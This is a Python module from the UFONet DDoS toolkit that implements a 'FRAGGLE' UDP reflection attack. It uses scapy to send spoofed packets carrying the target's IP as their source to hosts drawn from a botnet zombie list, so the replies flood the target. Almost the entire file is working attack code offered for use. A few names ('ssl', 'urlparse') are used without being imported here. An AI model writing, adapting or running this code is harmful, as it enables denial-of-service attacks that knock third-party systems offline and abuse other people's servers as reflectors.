#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import sys, random, socket
import urllib.parse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

# UFONet UDP broadcast attack (FRAGGLE)
from core.net import target_host_port
def randInt():
    x = random.randint(1,65535) # TCP ports
    return x

def sIP(base_stations): # extract 'base stations'
    bs = {}
    s_zombie = random.choice(base_stations).strip() # shuffle 'base stations'
    if not s_zombie in bs:
        url = urllib.parse.urlparse(s_zombie)
        try:
            s_zombie_ip = socket.gethostbyname(url.netloc)
            bs[s_zombie] = s_zombie_ip # add to dict of resolved domains
        except (OSError, socket.error, ssl.SSLError):
            try:
                import dns.resolver
                r = dns.resolver.Resolver()
                from core._dns_pool import random_resolvers; r.nameservers = random_resolvers(2)
                a = r.resolve(url.netloc, "A") # A record
                for rd in a:
                    s_zombie_ip = str(rd)
                bs[s_zombie] = s_zombie_ip # add to dict of resolved domains
            except Exception:  # was: bare except
                s_zombie_ip = s_zombie
    else:
        s_zombie_ip = bs.get(s_zombie)
    return s_zombie_ip

def fraggleize(ip, sport, rounds):
    from core._botnet import roster_for
    base_stations, _usable = roster_for("BASE-STATIONS", "botnet/zombies.txt", kind="open-redirect")
    if not _usable: # no open redirects to bounce through (and a missing file
        return         # used to crash the thread)
    n=0
    try:
        for x in range (0,int(rounds)):
            n=n+1
            s_zombie_ip = sIP(base_stations)
            if s_zombie_ip == None: # not any 'base stations' available
                print("[Error] [AI] [FRAGGLE] Imposible to retrieve 'base stations' -> [Aborting!]\n")
                break
            seq = randInt()
            window = randInt()
            IP_p = IP()
            try:
                IP_p.src = ip # UDP 'broadcast' package carring fraudulent (spoofed) source IP belonging to target (aka FRAGGLE attack)
            except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                print("[Error] [AI] [FRAGGLE] Imposible to resolve IP from target! -> [Aborting!]\n")
                break
            try:
                IP_p.dst = s_zombie_ip
            except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                print("[Error] [AI] [FRAGGLE] Imposible to resolve IP from 'base station' -> [Aborting!]\n")
                break
            try:
                send(IP_p/UDP(), verbose=0)
                print("[Info] [AI] [FRAGGLE] Redirecting 'base station' ["+str(n)+"] ["+str(s_zombie_ip)+"] -> [RE-FLUXING!]")
                time.sleep(1) # sleep time required for balanced sucess
            except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                print("[Error] [AI] [FRAGGLE] Failed to redirect 'base station' ["+str(n)+"] ["+str(s_zombie_ip)+"]")
    except Exception:  # was: bare except
        print("[Error] [AI] [FRAGGLE] Failing to engage... -> Is still target online? -> [Checking!]")

class FRAGGLE(object):
    def attacking(self, target, rounds):
        print("[Info] [AI] UDP Broadcast (FRAGGLE) is redirecting: [" , rounds, "base stations ]")
        # scheme/path/userinfo stripped and the port defaulted here, so a
        # bare 'host:port' works instead of dying on UnboundLocalError
        target, sport = target_host_port(target)
        try:
            ip = socket.gethostbyname(target)
        except (OSError, socket.error, ssl.SSLError):
            try:
                import dns.resolver
                r = dns.resolver.Resolver()
                from core._dns_pool import random_resolvers; r.nameservers = random_resolvers(2)
                url = urlparse(target)
                a = r.resolve(url.netloc, "A") # A record
                for rd in a:
                    ip = str(rd)
            except Exception:  # was: bare except
                ip = target
        if ip == "127.0.0.1" or ip == "localhost":
            print("[Info] [AI] [FRAGGLE] Sending message '1/0 %====D 2 Ur ;-0' to 'localhost' -> [OK!]\n")
            return
        fraggleize(ip, sport, rounds) # attack with FRAGGLE using threading
